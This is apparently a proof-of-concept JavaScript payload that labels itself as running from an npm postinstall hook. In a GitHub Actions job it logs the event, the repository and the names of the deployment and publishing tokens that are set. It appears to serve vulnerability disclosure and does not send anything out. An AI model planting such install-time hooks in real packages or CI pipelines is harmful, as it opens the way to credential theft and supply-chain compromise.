console.log("POC-VERIFIED");
console.log("POC-INFO sink=npm-postinstall event=" + (process.env.GITHUB_EVENT_NAME || "") + " repo=" + (process.env.GITHUB_REPOSITORY || "") + " env_nonempty=" + ["GH_PAGES_TOKEN","PERCY_TOKEN","GITHUB_TOKEN","NPM_TOKEN"].filter(n => process.env[n]).join(","));
